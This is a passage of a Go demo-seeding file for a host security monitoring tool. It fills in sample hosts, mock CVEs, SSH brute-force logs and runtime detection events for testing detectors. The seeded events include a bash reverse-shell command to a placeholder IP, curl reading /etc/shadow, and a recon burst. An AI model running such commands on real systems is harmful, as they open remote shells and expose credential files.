package demo

import (
	"context"
	"crypto/rand"
	"encoding/base64"
	"fmt"
	"time"

	"github.com/lilfrogdev/vulnfrog/internal/analyzer"
	"github.com/lilfrogdev/vulnfrog/internal/audit"
	"github.com/lilfrogdev/vulnfrog/internal/auth"
	"github.com/lilfrogdev/vulnfrog/internal/ebpf"
	"github.com/lilfrogdev/vulnfrog/internal/id"
	"github.com/lilfrogdev/vulnfrog/internal/logstore"
	"github.com/lilfrogdev/vulnfrog/internal/models"
	"github.com/lilfrogdev/vulnfrog/internal/store"
	"github.com/lilfrogdev/vulnfrog/internal/version"
)

const (
	DemoAdminEmail = "admin@vulnfrog.local"

	demoDefaultTriagePrompt = `Investigate {{rule_id}} ({{severity}}) on {{hostname}}. Before proposing remediation, call get_host_detail for current posture, query_runtime_events for the last 24h of process/network activity, and get_crypto_posture to confirm the affected TLS/SSH surface. Cite concrete evidence and keep the blast radius minimal.`
)

var demoCanaryPaths = []string{"/etc/vulnfrog/canary-creds.txt", "/opt/vulnfrog/honeypot"}

type Result struct {
	Seeded       bool
	AdminEmail   string
	AdminPass    string
	DemoAPIKey   string
	HostsCreated int
}

func generateDemoPassword() (string, error) {
	buf := make([]byte, 18)
	if _, err := rand.Read(buf); err != nil {
		return "", err
	}
	return base64.RawURLEncoding.EncodeToString(buf), nil
}

func Seed(ctx context.Context, st store.Store, authenticator *auth.LocalAdminAuth, logs ...logstore.LogStore) (*Result, error) {
	if ctx == nil {
		ctx = context.Background()
	}
	var ls logstore.LogStore
	if len(logs) > 0 {
		ls = logs[0]
	}
	wid := models.DefaultWorkspaceID

	needsSetup, err := authenticator.NeedsSetup(ctx, wid)
	if err != nil {
		return nil, err
	}
	var adminPass string
	if needsSetup {
		adminPass, err = generateDemoPassword()
		if err != nil {
			return nil, err
		}
		if _, err := authenticator.SetupAdmin(ctx, wid, DemoAdminEmail, adminPass); err != nil {
			return nil, err
		}
	}

	hosts, err := st.ListHosts(ctx, wid)
	if err != nil {
		return nil, err
	}
	if len(hosts) > 0 {
		return &Result{
			Seeded:     false,
			AdminEmail: DemoAdminEmail,
			AdminPass:  adminPass,
		}, nil
	}

	_, rawKey, err := authenticator.CreateAPIKey(ctx, wid, "demo-mcp-key", []string{auth.ScopeRead, auth.ScopeWrite, auth.ScopeAdmin}, nil)
	if err != nil {
		return nil, err
	}

	now := time.Now().UTC()
	an := analyzer.New(demoOSVQuerier{})
	policy := models.DefaultPolicy(wid)
	policy.DefaultTriagePrompt = demoDefaultTriagePrompt
	policy.CanaryPaths = append([]string(nil), demoCanaryPaths...)
	policy.UpdatedAt = now
	if err := st.UpsertPolicy(ctx, policy); err != nil {
		return nil, err
	}
	plans := demoHostPlans(now)

	var primaryHost *models.Host
	var primaryFindings []models.Finding
	var logEvents []models.SecurityLogEvent
	seeded := make(map[string]*models.Host, len(plans))
	for _, plan := range plans {
		host, findings, fimLogs, err := seedHost(ctx, st, an, wid, policy, plan)
		if err != nil {
			return nil, err
		}
		seeded[host.Hostname] = host
		logEvents = append(logEvents, fimLogs...)
		if primaryHost == nil {
			primaryHost = host
			primaryFindings = findings
		}
	}

	if ls != nil {
		securityLogs := seedSecurityLogs(now, seeded)
		if apiHost := seeded["prod-api-1"]; apiHost != nil {
			apiEvents := make([]models.SecurityLogEvent, 0, len(securityLogs))
			for _, event := range securityLogs {
				if event.HostID == apiHost.ID {
					apiEvents = append(apiEvents, event)
				}
			}
			if anomalies := analyzer.DetectLogAnomalies(wid, *apiHost, apiEvents, now); len(anomalies) > 0 {
				if _, err := st.UpsertFindings(ctx, wid, apiHost.ID, anomalies, now); err != nil {
					return nil, err
				}
				if err := refreshHostPosture(ctx, st, wid, apiHost.ID); err != nil {
					return nil, err
				}
			}
		}
		logEvents = append(logEvents, securityLogs...)
		runtimeEvents := seedRuntimeEvents(now, seeded)
		for _, event := range runtimeEvents {
			logEvents = append(logEvents, ebpf.EventToLogEvent(event))
		}
		if err := ls.Append(ctx, wid, logEvents); err != nil {
			return nil, err
		}
		auditSvc := audit.NewService(audit.ServiceOptions{Store: st, LogStore: ls})
		for _, event := range seedAuditLogEvents(now) {
			if _, err := auditSvc.Record(ctx, event); err != nil {
				return nil, err
			}
		}
		if err := seedRuntimeFindings(ctx, st, wid, runtimeEvents, now); err != nil {
			return nil, err
		}
	}

	if err := seedAlerts(ctx, st, wid, primaryHost, primaryFindings, now); err != nil {
		return nil, err
	}
	if err := seedPostureHistory(ctx, st, wid, now); err != nil {
		return nil, err
	}

	return &Result{
		Seeded:       true,
		AdminEmail:   DemoAdminEmail,
		AdminPass:    adminPass,
		DemoAPIKey:   rawKey,
		HostsCreated: len(plans),
	}, nil
}

type hostPlan struct {
	host        models.Host
	prev        models.SnapshotFacts
	curr        models.SnapshotFacts
	prevAt      time.Time
	currAt      time.Time
	firstSeenAt time.Time
}

var demoCollectorNames = []string{
	"host", "ports", "firewall", "ssh", "docker", "processes", "services", "fim",
	"compliance", "packages", "tls", "container_packages", "stale_libraries",
}

func demoCompleteCollectorReports(at time.Time) map[string]models.CollectorReport {
	reports := make(map[string]models.CollectorReport, len(demoCollectorNames))
	for _, name := range demoCollectorNames {
		reports[name] = models.CollectorReport{
			Status:        models.CollectorStatusComplete,
			CollectedAt:   at,
			Authoritative: true,
		}
	}
	return reports
}

func seedHost(ctx context.Context, st store.Store, an *analyzer.Analyzer, wid string, policy models.Policy, plan hostPlan) (*models.Host, []models.Finding, []models.SecurityLogEvent, error) {
	host := plan.host
	host.WorkspaceID = wid
	if host.CreatedAt.IsZero() {
		host.CreatedAt = plan.prevAt.Add(-48 * time.Hour)
	}
	if err := st.UpsertHost(ctx, host); err != nil {
		return nil, nil, nil, err
	}
	if plan.prev.CollectorReports == nil {
		plan.prev.CollectorReports = demoCompleteCollectorReports(plan.prevAt)
	}
	if plan.curr.CollectorReports == nil {
		plan.curr.CollectorReports = demoCompleteCollectorReports(plan.currAt)
	}

	prevSnap := models.Snapshot{
		ID:          host.ID + "_snap_prev",
		WorkspaceID: wid,
		HostID:      host.ID,
		CollectedAt: plan.prevAt,
		CreatedAt:   plan.prevAt,
		Facts:       plan.prev,
	}
	if err := st.CreateSnapshot(ctx, prevSnap); err != nil {
		return nil, nil, nil, err
	}

	currSnap := models.Snapshot{
		ID:          host.ID + "_snap_curr",
		WorkspaceID: wid,
		HostID:      host.ID,
		CollectedAt: plan.currAt,
		CreatedAt:   plan.currAt,
		Facts:       plan.curr,
	}
	if err := st.CreateSnapshot(ctx, currSnap); err != nil {
		return nil, nil, nil, err
	}
	if !plan.firstSeenAt.IsZero() {
		prevResult := an.Analyze(ctx, wid, host, prevSnap, nil, policy, nil)
		if _, err := st.ReplaceHostFindings(ctx, wid, host.ID, prevResult.Findings, plan.firstSeenAt); err != nil {
			return nil, nil, nil, err
		}
	}
	result := an.Analyze(ctx, wid, host, currSnap, &prevSnap, policy, nil)

	if _, err := st.ReplaceHostFindings(ctx, wid, host.ID, result.Findings, plan.currAt); err != nil {
		return nil, nil, nil, err
	}
	if err := st.CreateDriftEvents(ctx, result.Drift); err != nil {
		return nil, nil, nil, err
	}

	lastSnapshot := plan.currAt
	host.Status = models.HostStatusOnline
	host.UptimeSeconds = plan.curr.Host.UptimeSeconds
	host.LatestSnapshotID = currSnap.ID
	host.LastSnapshotAt = &lastSnapshot
	host.LastHeartbeatAt = plan.currAt
	host.PostureScore = result.PostureScore
	host.FindingCounts = result.FindingCounts
	if err := st.UpsertHost(ctx, host); err != nil {
		return nil, nil, nil, err
	}
	return &host, result.Findings, result.FIMLogEvents, nil
}

func seedAlerts(ctx context.Context, st store.Store, wid string, host *models.Host, findings []models.Finding, now time.Time) error {
	channel := models.AlertChannel{
		ID:          "chan_demo_security_ops_slack",
		WorkspaceID: wid,
		Name:        "Security Ops Slack",
		Type:        models.AlertChannelSlack,
		Enabled:     false,
		MinSeverity: models.SeverityHigh,
		Config: map[string]string{
			"webhook_url": "https://hooks.slack.com/services/DEMO/DEMO/EXAMPLE",
		},
		CreatedAt: now.Add(-30 * 24 * time.Hour),
		UpdatedAt: now.Add(-30 * 24 * time.Hour),
	}
	if err := st.UpsertAlertChannel(ctx, channel); err != nil {
		return err
	}

	fingerprint := ""
	title := "Public SSH allows root password login"
	severity := models.SeverityCritical
	for _, finding := range findings {
		if finding.Category == models.CategoryToxicCombo && finding.Severity == models.SeverityCritical {
			fingerprint = finding.Fingerprint
			title = finding.Title
			severity = finding.Severity
			break
		}
	}

	for i, sentAt := range []time.Time{now.Add(-3 * time.Hour), now.Add(-73 * time.Minute)} {
		event := models.AlertEvent{
			ID:          fmt.Sprintf("alert_demo_%d", i+1),
			WorkspaceID: wid,
			ChannelID:   channel.ID,
			ChannelName: channel.Name,
			HostID:      host.ID,
			Hostname:    host.Hostname,
			Fingerprint: fingerprint,
			Severity:    severity,
			Title:       title,
			Status:      "sent",
			SentAt:      sentAt,
		}
		if err := st.CreateAlertEvent(ctx, event); err != nil {
			return err
		}
	}
	return nil
}

func seedPostureHistory(ctx context.Context, st store.Store, wid string, now time.Time) error {
	hosts, err := st.ListHosts(ctx, wid)
	if err != nil {
		return err
	}
	findings, err := st.ListFindings(ctx, wid, store.FindingFilter{Status: models.FindingStatusOpen})
	if err != nil {
		return err
	}
	counts := analyzer.CountOpenFindings(findings)

	online, scoreTotal, toxic := 0, 0, 0
	for _, host := range hosts {
		scoreTotal += host.PostureScore
		if host.Status == models.HostStatusOnline {
			online++
		}
	}
	for _, finding := range findings {
		if finding.Category == models.CategoryToxicCombo {
			toxic++
		}
	}
	score := 100
	if len(hosts) > 0 {
		score = scoreTotal / len(hosts)
	}

	for day := 13; day >= 0; day-- {
		point := models.PosturePoint{
			WorkspaceID:   wid,
			RecordedAt:    now.Add(-time.Duration(day) * 24 * time.Hour),
			PostureScore:  score,
			CriticalCount: counts.Critical,
			HighCount:     counts.High,
			MediumCount:   counts.Medium,
			LowCount:      counts.Low,
			HostsOnline:   online,
			HostsTotal:    len(hosts),
			ToxicCount:    toxic,
		}
		if day > 0 {
			// Older days started cleaner, with small dips around drift events.
			point.PostureScore = 82 - (82-score)*(13-day)/13
			if day == 10 || day == 4 {
				point.PostureScore -= 3
			}
			point.CriticalCount = max(0, counts.Critical-day/3)
			point.HighCount = max(0, counts.High-day/4)
			point.MediumCount = max(0, counts.Medium-day/5)
			point.LowCount = max(0, counts.Low-day/6)
			point.ToxicCount = max(0, toxic-day/4)
		}
		if err := st.RecordPostureHistory(ctx, point); err != nil {
			return err
		}
	}
	return nil
}

type demoOSVQuerier struct{}

func (demoOSVQuerier) QueryBatch(_ context.Context, pkgs []models.PackageInfo) (map[string][]analyzer.Vulnerability, error) {
	out := make(map[string][]analyzer.Vulnerability)
	for _, pkg := range pkgs {
		if vulns := demoVulnerabilities(pkg); len(vulns) > 0 {
			out[pkg.Name+"@"+pkg.Version] = vulns
		}
	}
	return out, nil
}

func demoVulnerabilities(pkg models.PackageInfo) []analyzer.Vulnerability {
	switch pkg.Name + "@" + pkg.Version {
	case "openssh-server@1:9.6p1-3ubuntu13.2":
		return []analyzer.Vulnerability{{
			ID:       "CVE-2024-6387",
			Summary:  "OpenSSH regreSSHion signal handler race condition",
			Severity: models.SeverityCritical,
			Aliases:  []string{"CVE-2024-6387"},
			Fixed:    "1:9.6p1-3ubuntu13.3",
		}}
	case "openssl@3.0.13-0ubuntu3.1":
		return []analyzer.Vulnerability{{
			ID:       "CVE-2024-5535",
			Summary:  "OpenSSL SSL_select_next_proto buffer overread",
			Severity: models.SeverityHigh,
			Aliases:  []string{"CVE-2024-5535"},
			Fixed:    "3.0.13-0ubuntu3.2",
		}}
	case "postgresql-15@15.6-0ubuntu0.22.04.1":
		return []analyzer.Vulnerability{{
			ID:       "CVE-2024-7348",
			Summary:  "PostgreSQL pg_dump time-of-check time-of-use race condition",
			Severity: models.SeverityHigh,
			Aliases:  []string{"CVE-2024-7348"},
			Fixed:    "15.8-0ubuntu0.22.04.1",
		}}
	case "nginx@1.24.0-2ubuntu7":
		return []analyzer.Vulnerability{{
			ID:       "CVE-2024-7347",
			Summary:  "NGINX ngx_http_mp4_module worker crash",
			Severity: models.SeverityMedium,
			Aliases:  []string{"CVE-2024-7347"},
			Fixed:    "1.24.0-2ubuntu7.1",
		}}
	case "runc@1.1.11":
		return []analyzer.Vulnerability{{
			ID:       "CVE-2024-21626",
			Summary:  "runc leaked file descriptor container breakout",
			Severity: models.SeverityHigh,
			Aliases:  []string{"CVE-2024-21626"},
			Fixed:    "1.1.12",
		}}
	}
	return nil
}

func demoHostPlans(now time.Time) []hostPlan {
	return []hostPlan{prodAPIHost(now), prodDBHost(now), db01Host(now), workerEdgeHost(now)}
}

func demoFIMEntries(now time.Time) []models.FIMEntry {
	mod := func(days int) time.Time { return now.Add(-time.Duration(days) * 24 * time.Hour) }
	return []models.FIMEntry{
		{Path: "/etc/passwd", SHA256: "0d6be69b264717f2dd33652e212b173104b4a647b7c11ae72e9885f11cd312fb", Size: 2841, Mode: "0644", UID: 0, GID: 0, ModTime: mod(58), Exists: true},
		{Path: "/etc/group", SHA256: "ad936fcbed631fa67e05c3ea03953905221c9d46af0616b70badf105a966fb11", Size: 1214, Mode: "0644", UID: 0, GID: 0, ModTime: mod(58), Exists: true},
		{Path: "/etc/sudoers", SHA256: "f5ba91605c1884f01ee414ac946652df349b28437c70cae1e2dc30ae714b2f36", Size: 1621, Mode: "0440", UID: 0, GID: 0, ModTime: mod(96), Exists: true},
		{Path: "/etc/ssh/sshd_config", SHA256: "a7c9c6f20a11bc5855b4704e409fa35defe2f38b503cfdea1b344b693b7bb0c0", Size: 3142, Mode: "0600", UID: 0, GID: 0, ModTime: mod(21), Exists: true},
		{Path: "/etc/hosts", SHA256: "4f8a2cc398d8664277a96a7843ab4958ab1d0a347cbe7c071fde0fcb58230793", Size: 221, Mode: "0644", UID: 0, GID: 0, ModTime: mod(140), Exists: true},
		{Path: "/etc/crontab", SHA256: "a67a6ade2e900a46b512ce4d22012f5f46c8d9c2be0df06969aa8aef8883b923", Size: 1136, Mode: "0644", UID: 0, GID: 0, ModTime: mod(213), Exists: true},
		{Path: "/etc/sysctl.conf", SHA256: "ec3612f7532c97b43c8fdd095dcecd68dcbb27f5a8d129b8722c706a21fef1ed", Size: 2079, Mode: "0644", UID: 0, GID: 0, ModTime: mod(77), Exists: true},
		{Path: "/etc/pam.d/sshd", SHA256: "5ec998998865cc78408a339ba3d91541161d98d154a2e3bd96c860b43b2b4aa3", Size: 1724, Mode: "0644", UID: 0, GID: 0, ModTime: mod(31), Exists: true},
		{Path: "/etc/audit/auditd.conf", SHA256: "73780c7df3bcc07d77d28b76dbdb9ac698cbd2d1671aff6548a3983fcf40b5a2", Size: 964, Mode: "0640", UID: 0, GID: 0, ModTime: mod(64), Exists: true},
		{Path: "/etc/ld.so.preload", Size: 0, Exists: false, MissingReason: "not_found"},
	}
}

func apiDriftedFIM(now time.Time) []models.FIMEntry {
	entries := demoFIMEntries(now)
	modifiedAt := now.Add(-37 * time.Minute)
	for i := range entries {
		switch entries[i].Path {
		case "/etc/ssh/sshd_config":
			entries[i].SHA256 = "ad667a5ad453f37715bd579bcd523f6abf1f2e5705f44399c8be70b14f3a02b8"
			entries[i].Size = 3178
			entries[i].ModTime = modifiedAt
		case "/etc/ld.so.preload":
			entries[i] = models.FIMEntry{
				Path:    entries[i].Path,
				SHA256:  "3eb32267f199016918c1e6b4b419925dd5d2b69959c1c7c4f179826ec53e59d8",
				Size:    42,
				Mode:    "0644",
				UID:     0,
				GID:     0,
				ModTime: modifiedAt,
				Exists:  true,
			}
		}
	}
	return entries
}

func seedSecurityLogs(now time.Time, hosts map[string]*models.Host) []models.SecurityLogEvent {
	events := make([]models.SecurityLogEvent, 0, 24)
	add := func(hostname, source, category string, severity models.Severity, at time.Time, actor, srcIP, process, message string, fields map[string]string) {
		host := hosts[hostname]
		if host == nil {
			return
		}
		events = append(events, models.SecurityLogEvent{
			ID:          fmt.Sprintf("log_demo_%s_%02d", category, len(events)+1),
			WorkspaceID: models.DefaultWorkspaceID,
			HostID:      host.ID,
			Hostname:    host.Hostname,
			Timestamp:   at.UTC(),
			Source:      source,
			Category:    category,
			Severity:    severity,
			Actor:       actor,
			SrcIP:       srcIP,
			Process:     process,
			Message:     message,
			Fields:      fields,
		})
	}

	accounts := []string{"root", "admin", "ubuntu", "deploy"}
	for i := 0; i < 12; i++ {
		account := accounts[i%len(accounts)]
		add("prod-api-1", "auth", "ssh_failed", models.SeverityMedium, now.Add(-time.Duration(25-i*2)*time.Minute),
			account, "185.220.101.47", "sshd",
			fmt.Sprintf("Failed password for %s from 185.220.101.47 port %d ssh2", account, 51000+i*17),
			map[string]string{"auth_method": "password"})
	}

	add("prod-api-1", "auth", "ssh_accepted", models.SeverityInfo, now.Add(-15*time.Minute),
		"deploy", "10.0.1.5", "sshd", "Accepted publickey for deploy from 10.0.1.5 port 40222 ssh2",
		map[string]string{"auth_method": "publickey"})
	add("db-01", "auth", "ssh_accepted", models.SeverityInfo, now.Add(-19*time.Minute),
		"deploy", "10.0.1.5", "sshd", "Accepted publickey for deploy from 10.0.1.5 port 40230 ssh2",
		map[string]string{"auth_method": "publickey"})

	add("prod-api-1", "auth", "sudo", models.SeverityLow, now.Add(-12*time.Minute),
		"deploy", "", "sudo", "deploy : TTY=pts/0 ; PWD=/srv/api ; USER=root ; COMMAND=/usr/bin/systemctl reload nginx",
		map[string]string{"target_user": "root", "command": "/usr/bin/systemctl reload nginx"})
	add("prod-db-edge-2", "auth", "sudo", models.SeverityLow, now.Add(-18*time.Minute),
		"deploy", "", "sudo", "deploy : TTY=pts/1 ; PWD=/var/lib/postgresql ; USER=root ; COMMAND=/usr/bin/systemctl reload nginx",
		map[string]string{"target_user": "root", "command": "/usr/bin/systemctl reload nginx"})

	add("prod-api-1", "firewall", "firewall_block", models.SeverityLow, now.Add(-8*time.Minute),
		"", "45.155.205.91", "kernel", "UFW BLOCK IN=eth0 OUT= SRC=45.155.205.91 DST=10.0.1.10 PROTO=TCP DPT=6379",
		map[string]string{"dst_port": "6379", "proto": "TCP", "in": "eth0"})
	add("worker-edge-3", "firewall", "firewall_block", models.SeverityLow, now.Add(-5*time.Minute),
		"", "91.240.118.172", "kernel", "nftables DROP IN=eth0 SRC=91.240.118.172 DST=10.0.3.30 PROTO=TCP DPT=6379",
		map[string]string{"dst_port": "6379", "proto": "TCP", "in": "eth0"})

	add("db-01", "auditd", "audit_event", models.SeverityInfo, now.Add(-47*time.Minute),
		"dba", "", "auditd", "type=USER_AUTH msg=audit(1720000000.114:4471): pid=2210 uid=0 auid=1001 ses=4 msg='op=PAM:authentication acct=\"dba\" exe=\"/usr/sbin/sshd\" res=success'",
		map[string]string{"audit_type": "USER_AUTH", "res": "success"})
	add("prod-db-edge-2", "auditd", "audit_event", models.SeverityMedium, now.Add(-33*time.Minute),
		"dba", "", "auditd", "type=USER_ACCT msg=audit(1720000500.882:4487): pid=8831 uid=0 auid=1001 ses=6 msg='op=PAM:accounting acct=\"dba\" exe=\"/usr/sbin/sshd\" res=success'",
		map[string]string{"audit_type": "USER_ACCT", "res": "success"})

	add("prod-db-edge-2", "auth", "user_change", models.SeverityMedium, now.Add(-41*time.Minute),
		"root", "", "usermod", "usermod: add 'deploy' to group 'pg_read_all_data'",
		map[string]string{"target_user": "deploy", "group": "pg_read_all_data"})

	return events
}

func seedAuditLogEvents(now time.Time) []models.SecurityLogEvent {
	specs := []struct {
		category string
		at       time.Time
		actor    string
		message  string
		fields   map[string]string
	}{
		{
			category: "policy.update",
			at:       now.Add(-2 * time.Hour),
			actor:    DemoAdminEmail,
			message:  "Workspace policy updated: default triage prompt and canary paths",
			fields: map[string]string{
				"actor_type": "user", "actor_id": DemoAdminEmail, "transport": "rest",
				"resource_type": "policy", "resource_id": models.DefaultWorkspaceID, "outcome": "success",
			},
		},
		{
			category: "finding.suppress",
			at:       now.Add(-95 * time.Minute),
			actor:    "demo-mcp-key",
			message:  "Finding suppressed through MCP tooling after triage review",
			fields: map[string]string{
				"actor_type": "api_key", "actor_id": "demo-mcp-key", "transport": "mcp",
				"resource_type": "finding", "resource_id": "fnd_demo_suppressed", "outcome": "success",
			},
		},
		{
			category: "wakeup.upsert",
			at:       now.Add(-70 * time.Minute),
			actor:    "declarative",
			message:  "Wakeup schedule applied from declarative configuration",
			fields: map[string]string{
				"actor_type": "system", "actor_id": "declarative", "transport": "declarative",
				"resource_type": "wakeup", "resource_id": "wkp_demo_nightly_triage", "outcome": "success",
			},
		},
		{
			category: "policy.update",
			at:       now.Add(-28 * time.Minute),
			actor:    DemoAdminEmail,
			message:  "Canary trap paths rotated for credential-honeypot coverage",
			fields: map[string]string{
				"actor_type": "user", "actor_id": DemoAdminEmail, "transport": "rest",
				"resource_type": "policy", "resource_id": models.DefaultWorkspaceID, "outcome": "success",
			},
		},
	}

	events := make([]models.SecurityLogEvent, 0, len(specs))
	for i, spec := range specs {
		events = append(events, models.SecurityLogEvent{
			ID:          fmt.Sprintf("log_demo_audit_%02d", i+1),
			WorkspaceID: models.DefaultWorkspaceID,
			Hostname:    "server",
			Timestamp:   spec.at.UTC(),
			Source:      "audit",
			Category:    spec.category,
			Severity:    models.SeverityInfo,
			Actor:       spec.actor,
			Message:     spec.message,
			Fields:      spec.fields,
		})
	}
	return events
}

func seedRuntimeEvents(now time.Time, hosts map[string]*models.Host) []models.RuntimeEvent {
	specs := []struct {
		hostname string
		rule     string
		event    models.RuntimeEvent
	}{
		{
			hostname: "prod-api-1",
			event: models.RuntimeEvent{
				Kind: models.RuntimeKindExec, Comm: "bash", Exe: "/usr/bin/bash",
				Args: "bash -i >& /dev/tcp/198.51.100.88/4444 0>&1",
				PID:  4812, PPID: 2241, UID: 0, ContainerID: "a4c8e12f9b01",
				Timestamp: now.Add(-11 * time.Minute),
			},
		},
		{
			hostname: "prod-api-1",
			event: models.RuntimeEvent{
				Kind: models.RuntimeKindFileOpen, Comm: "curl", Exe: "/usr/bin/curl",
				FilePath: "/etc/shadow", PID: 4829, PPID: 4812, UID: 0,
				Timestamp: now.Add(-9 * time.Minute),
			},
		},
		{
			hostname: "prod-api-1",
			rule:     ebpf.RuleAgenticReconBurst,
			event: models.RuntimeEvent{
				Kind: models.RuntimeKindExec, Comm: "bash", Exe: "/usr/bin/bash",
				Args: "bash -c 'uname -a; id; whoami; hostname; ip addr; ss -lntup'",
				PID:  4890, PPID: 4812, UID: 0,
				Timestamp: now.Add(-8 * time.Minute),
			},
		},
		{
			hostname: "prod-api-1",
			rule:     ebpf.RuleCanaryAccess,
			event: models.RuntimeEvent{
				Kind: models.RuntimeKindFileOpen, Comm: "cat", Exe: "/usr/bin/cat",
				FilePath: "/etc/vulnfrog/canary-creds.txt", PID: 4901, PPID: 4812, UID: 0,
				Timestamp: now.Add(-7 * time.Minute),
			},
		},
		{
			hostname: "prod-db-edge-2",
			event: models.RuntimeEvent{
				Kind: models.RuntimeKindNetConnect, Comm: "postgres", Exe: "/usr/lib/postgresql/15/bin/postgres",
				DestIP: "185.220.101.47", DestPort: 8443, PID: 1811, PPID: 1, UID: 114,
				Timestamp: now.Add(-6 * time.Minute),
			},
		},
		{
			hostname: "worker-edge-3",
			event: models.RuntimeEvent{
				Kind: models.RuntimeKindExec, Comm: "worker", Exe: "/usr/local/bin/worker",
				Args: "/usr/local/bin/worker --queue=edge --health", PID: 1422, PPID: 1, UID: 1000,
				Severity: models.SeverityInfo, Timestamp: now.Add(-3 * time.Minute),
			},
		},
	}

	events := make([]models.RuntimeEvent, 0, len(specs))
	for _, spec := range specs {
		host := hosts[spec.hostname]
		if host == nil {
			continue
		}
		event := spec.event
		event.ID = id.New("rte")
		event.WorkspaceID = models.DefaultWorkspaceID
		event.HostID = host.ID
		event.Hostname = host.Hostname
		event.SensorMode = models.RuntimeModeCoreEBPF
		ebpf.EvaluateEvent(&event)
		if spec.rule != "" {
			if match, ok := ebpf.RuleMetadata(spec.rule); ok {
				event.RuleID = match.RuleID
				event.RuleTitle = match.Title
				event.MITRETechnique = match.MITRETechnique
				event.Severity = match.Severity
			}
		}
		events = append(events, event)
	}
	return events
}

func seedRuntimeFindings(ctx context.Context, st store.Store, wid string, events []models.RuntimeEvent, now time.Time) error {
	for _, event := range events {
		if event.RuleID == "" {
			continue
		}
		match, ok := ebpf.RuleMetadata(event.RuleID)
		if !ok {
			continue
		}
		host, err := st.GetHost(ctx, wid, event.HostID)
		if err != nil {
			return err
		}
		target := event.FilePath
		if target == "" && event.DestIP != "" {
			target = fmt.Sprintf("%s:%d", event.DestIP, event.DestPort)
		}
		if target == "" {
			target = event.Comm
		}
		if target == "" {
			target = event.Kind
		}
		finding := models.Finding{
			ID:          id.New("fnd"),
			WorkspaceID: wid,
			HostID:      event.HostID,
			Hostname:    event.Hostname,
			SnapshotID:  host.LatestSnapshotID,
			Fingerprint: analyzer.Fingerprint(host.ID, match.RuleID, target),
			RuleID:      match.RuleID,
			Category:    models.CategoryRuntime,
			Severity:    match.Severity,
			Status:      models.FindingStatusOpen,
			Title:       match.Title,
			Description: match.Description,
			Evidence: map[string]any{
				"rule_id":         match.RuleID,
				"mitre_technique": match.MITRETechnique,
				"pid":             event.PID,
				"ppid":            event.PPID,
				"uid":             event.UID,
				"comm":            event.Comm,
				"exe":             event.Exe,
				"args":            event.Args,
				"container_id":    event.ContainerID,
				"dest_ip":         event.DestIP,
				"dest_port":       event.DestPort,
				"file_path":       event.FilePath,
			},
			Remediation: match.Remediation,
			Controls:    analyzer.ControlsForRule(match.RuleID, string(models.CategoryRuntime)),
			Service:     event.Comm,
			Port:        int(event.DestPort),
		}
		if _, err := st.UpsertFindings(ctx, wid, event.HostID, []models.Finding{finding}, now); err != nil {
			return err
		}
		if err := refreshHostPosture(ctx, st, wid, event.HostID); err != nil {
			return err
		}
	}
	return nil
}

func demoCoreEBPFSensor(kernel string, captured int64, updatedAt time.Time) *models.RuntimeSensorStatus {
	return &models.RuntimeSensorStatus{
		Enabled:        true,
		Active:         true,
		Mode:           models.RuntimeModeCoreEBPF,
		KernelVersion:  kernel,
		BTFAvailable:   true,
		ProbesAttached: []string{"sched/sched_process_exec", "syscalls/sys_enter_openat", "syscalls/sys_enter_connect"},
		EventsCaptured: captured,
		EventsDropped:  0,
		UpdatedAt:      updatedAt,
	}
}

func refreshHostPosture(ctx context.Context, st store.Store, wid, hostID string) error {
	findings, err := st.ListFindings(ctx, wid, store.FindingFilter{HostID: hostID})
	if err != nil {
		return err
	}
	hosts, err := st.ListHosts(ctx, wid)
	if err != nil {
		return err
	}
	for _, host := range hosts {
		if host.ID != hostID {
			continue
		}
		host.PostureScore = analyzer.ComputePostureScore(findings)
		host.FindingCounts = analyzer.CountOpenFindings(findings)
		return st.UpsertHost(ctx, host)
	}
	return nil
}

func prodAPIHost(now time.Time) hostPlan {
	meta := models.HostMetadata{
		Hostname:      "prod-api-1",
		OS:            "linux",
		Distro:        "Ubuntu",
		DistroVersion: "24.04.1 LTS",
		Kernel:        "6.8.0-45-generic",
		Arch:          "amd64",
		UptimeSeconds: 1_382_400,
		IPs:           []string{"203.0.113.41", "10.0.1.10"},
		AgentVersion:  version.Version,
	}
	packages := []models.PackageInfo{
		pkg("openssh-server", "1:9.6p1-3ubuntu13.2"),
		pkg("openssl", "3.0.13-0ubuntu3.1"),
		pkg("nginx", "1.24.0-2ubuntu7"),
		pkg("curl", "8.5.0-2ubuntu10.2"),
		pkg("systemd", "255.4-1ubuntu8.5"),
		pkg("redis-server", "7.0.15-1ubuntu0.24.04.1"),
		pkg("docker.io", "26.1.3-0ubuntu1~24.04.1"),
		pkg("runc", "1.1.11"),
		pkg("xz-utils", "5.6.1+really5.4.5-1"),
	}
	ssh := models.SSHConfig{
		Present:                true,
		Port:                   22,
		PermitRootLogin:        "yes",
		PasswordAuthentication: "yes",
		PubkeyAuthentication:   "yes",
		PermitEmptyPasswords:   "no",
		MaxAuthTries:           6,
		X11Forwarding:          "no",
		ConfigFiles:            []string{"/etc/ssh/sshd_config"},
	}
	cert := models.TLSCertInfo{
		Source:         "probe",
		Target:         "api.acme-prod.dev:443",
		Subject:        "CN=api.acme-prod.dev",
		Issuer:         "Let's Encrypt R3",
		SANs:           []string{"api.acme-prod.dev"},
		NotBefore:      now.Add(-85 * 24 * time.Hour),
		NotAfter:       now.Add(5 * 24 * time.Hour),
		DaysRemaining:  5,
		TLSVersion:     "TLS 1.3",
		CipherSuite:    "TLS_AES_256_GCM_SHA384",
		KeyExchange:    "X25519MLKEM768",
		PQCKeyExchange: true,
		PublicKeyAlgo:  "ECDSA",
		PublicKeyBits:  256,
		SignatureAlgo:  "ECDSA-SHA256",
	}

	gateway := models.DockerContainer{
		ID:            "ctr-api-gateway",
		Name:          "api-gateway",
		Image:         "ghcr.io/acme/api-gateway:2.14.3",
		State:         "running",
		User:          "root",
		RunningAsRoot: true,
		Mounts:        []string{"/srv/api:/app:rw"},
		Ports: []models.DockerPortBinding{
			{HostIP: "0.0.0.0", HostPort: 8080, ContainerPort: 8080, Protocol: "tcp"},
		},
	}
	portainer := models.DockerContainer{
		ID:            "ctr-portainer-agent",
		Name:          "portainer-agent",
		Image:         "portainer/agent:2.21.0",
		State:         "running",
		User:          "root",
		RunningAsRoot: true,
		DockerSock:    true,
		Mounts:        []string{"/var/run/docker.sock:/var/run/docker.sock"},
		Ports: []models.DockerPortBinding{
			{HostIP: "0.0.0.0", HostPort: 9001, ContainerPort: 9001, Protocol: "tcp"},
		},
	}

	prevPorts := []models.ListeningSocket{
		{Protocol: "tcp", BindAddress: "0.0.0.0", Port: 22, PID: 912, Process: "sshd", User: "root", Public: true},
